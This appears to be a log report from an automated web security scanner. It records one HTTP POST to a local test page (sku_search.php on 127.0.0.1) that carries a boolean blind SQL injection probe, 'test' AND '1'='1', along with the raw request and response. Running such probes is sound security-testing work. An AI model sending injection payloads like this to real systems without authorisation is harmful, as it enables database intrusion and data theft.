# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_search_sqli_blind_boo
- **Call ID**: 3Eyhx85fXIdXcD7bpgixa5HYywh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test%27%20AND%20%271%27%3D%271
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (304 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 51
Content-Type: application/x-www-form-urlencoded

search=test%2527%2520AND%2520%25271%2527%253D%25271
[info] remote 127.0.0.1:8081 is open
[info] dns: 167ns, connect: 290.025µs, server: 28.758949ms, total: 29.94848ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:304] saved to /home/djx/yakit-projects/temp/http-request-3071617776.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-2250409381.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:49:19 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
